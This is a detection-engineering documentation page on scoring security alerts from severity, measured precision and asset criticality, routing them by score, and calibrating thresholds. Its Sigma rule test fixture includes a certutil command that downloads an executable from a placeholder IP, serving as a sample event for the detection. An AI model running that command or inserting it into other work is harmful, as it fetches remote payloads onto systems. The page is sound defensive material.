# Risk scoring and routing

> Score each alert from severity, measured precision and asset criticality, route it by score, and calibrate the thresholds against closed alerts.

Source: https://detection.studio/docs/scoring

A noisy medium rule on a kiosk can wake the person on call while a precise detection on a domain controller waits for a weekly review. That's a risk of routing alerts by `level` alone.

The figures are examples. Take the structure of the formula and thresholds below and set the values using alerts your team has already investigated and closed.

> [!TIP] Page summary
> - Give every rule a `level` and a measured `precision`, and keep asset criticality in a lookup.
> - Compute `risk_score` in a pipeline template and route on it.
> - Let tier 1 rules page whatever their score, and recalibrate the thresholds every quarter.
> - Chain quiet rules in the risk bucket with a [correlation](https://detection.studio/docs/correlation), and score tempo with a [model outside the SIEM](https://detection.studio/docs/baselining).

## Scoring each alert

| Input | Source | Owner | Values |
| --- | --- | --- | --- |
| Severity | Sigma `level` | Rule author | `informational` 10, `low` 25, `medium` 50, `high` 75, `critical` 100 |
| Confidence | `precision`, true positives over closed alerts in 90 days, duplicates left out | Detection engineering | New rule 0.1, tuned behaviour rule 0.4, indicator of compromise (IOC) match 0.9 |
| Criticality | `asset_criticality` lookup on host or user | Asset or identity team | Workstation 1, server or admin 2, domain controller or tier-0 identity 3 |

With `risk_score = severity × precision × criticality`, the same tuned medium rule scores 60 on a domain controller and 20 on a laptop. Use closed tickets to measure precision so the score reflects how often the rule was right.

Keep precision in a custom top-level key, which a [pipeline template](https://detection.studio/docs/data-quality/field-mapping#settings-per-rule) reads as a custom attribute. A tag can't be multiplied and a lookup keyed on title breaks on a rename.

```sigma live targets="splunk" focus="5,12-14"
title: Certutil download
logsource:
  product: windows
  category: process_creation
precision: 0.4
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
level: medium
tags:
  - attack.t1105
  - attack.command-and-control
```
```json events
[
  {"_expect": true, "_note": "download", "Computer": "dc01.contoso.com", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -split -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": false, "_note": "certificate check", "Computer": "ws12.contoso.com", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -verify cert.cer"}
]
```
```yaml pipeline target="splunk" focus="4-5,10-12,16-21"
name: Risk score and route
priority: 100
vars:
  precision: 0.1
  severity: {informational: 10, low: 25, medium: 50, high: 75, critical: 100}
postprocessing:
  - id: risk_score
    type: template
    template: |-
      {%- set sev = pipeline.vars.severity[rule.level.name | lower] -%}
      {%- set prec = rule.custom_attributes.get("precision", pipeline.vars.precision) -%}
      {%- set hunt = "detection.threat-hunting" in rule.tags | map("string") | list -%}
      {{ query }}
      | lookup asset_criticality host AS Computer OUTPUT criticality
      | eval risk_score={{ sev * prec }}*coalesce(criticality, 2)
      {% if hunt -%}
      | eval route="hunt"
      {%- elif rule.level.name == "INFORMATIONAL" -%}
      | eval route="risk"
      {%- else -%}
      | eval route=case(risk_score>=60, "page", risk_score>=30, "ticket", risk_score>=5, "risk", true(), "drop")
      {%- endif %}
```

Delete `precision` and the default 0.1 stops an unmeasured rule paging anyone. `level: informational` forces the `risk` route so a [correlation](https://detection.studio/docs/correlation) still sees the match.

## Routing by score

<Flow title="One alert from score to route" :steps="[
  { label: 'Alert', kind: 'event', sub: 'level, precision and asset from the lookup' },
  { label: 'risk_score', kind: 'field', sub: 'severity × precision × criticality', via: 'pipeline template', accent: true },
  { label: 'Route', kind: 'decision', branches: [
    { label: 'Page', kind: 'action', sub: '60 and above' },
    { label: 'Ticket', kind: 'action', sub: '30 to 59' },
    { label: 'Risk bucket', kind: 'action', sub: '5 to 29' },
    { label: 'Drop', kind: 'action', sub: 'below 5, rewrite the rule' },
  ] },
]" />

| Route | Score | Example (score) | Action |
| --- | --- | --- | --- |
| Page | 60 and above | `critical`, precision 0.4, domain controller (120) | On-call, minutes |
| Ticket | 30 to 59 | `medium`, precision 0.4, server (40) | security operations centre (SOC) queue, same day |
| Risk bucket | 5 to 29, or `informational` | Habit rule | Counted by correlations only |
| Hunt queue | `detection.threat-hunting` tag | SigmaHQ `rules-threat-hunting` rule | Weekly review by a hunter |
| Drop | Below 5 | `high`, precision 0.02, workstation (1.5) | Rewrite or delete the rule |

Move the thresholds until on-call reads every page in full. Rewrite a rule that keeps landing in drop higher up the [Pyramid of Pain](https://detection.studio/docs/behaviour), or delete it.

## Calibrating the model

Precision measured over four or five alerts is noise. A rule with four closed alerts in 90 days, one of them a true positive, reads 0.25. One more true positive would make it 0.4. Keep the pipeline's default until a rule has enough closed alerts to trust the ratio, and pick that count deliberately, since a rare high-value rule may not reach it for years.

| Case | Handling in this model |
| --- | --- |
| New rule, no closed alerts | Default precision 0.1, so it goes to the risk bucket or a ticket while it runs in shadow |
| Few closed alerts | Keep the default, and review every match by hand |
| Rule that fires once a year on real attacks | Route by [tier](https://detection.studio/docs/detection-as-code#tiering-a-large-rule-set), since precision can't be measured |
| Asset missing from the lookup | `coalesce(criticality, 2)` treats it as a server, so an unknown host doesn't drop out of the queue |
| Closed as benign true positive | Counts against precision, since on-call still read the page. It calls for a [filter](https://detection.studio/docs/filtering), where a false positive calls for a change to the rule, so track the two shares apart |
| Closing reasons left blank | Precision can't be computed, so make the reason a required field |

Check the routes against outcomes every quarter. Count the true positives that arrived as tickets or in the risk bucket, and the pages that closed as false positives. A true positive that sat in the queue overnight means a threshold or a criticality value is too low. Pages that on-call stops reading mean the page threshold is too low.

A rule for [DCSync](https://detection.studio/docs/deeper/dcsync) or a [honeytoken](https://detection.studio/docs/deeper/honeytokens) should page on its first match, whatever its measured precision. High-impact detections don't fit an average, so mark them tier 1 and check the tier in the template before the score.

## References

- [Sigma rules specification: level](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-rules-specification.md)
- [pySigma: processing pipelines](https://sigmahq-pysigma.readthedocs.io/en/latest/Processing_Pipelines.html)
- [Palantir: Alerting and Detection Strategy framework](https://github.com/palantir/alerting-detection-strategy-framework)
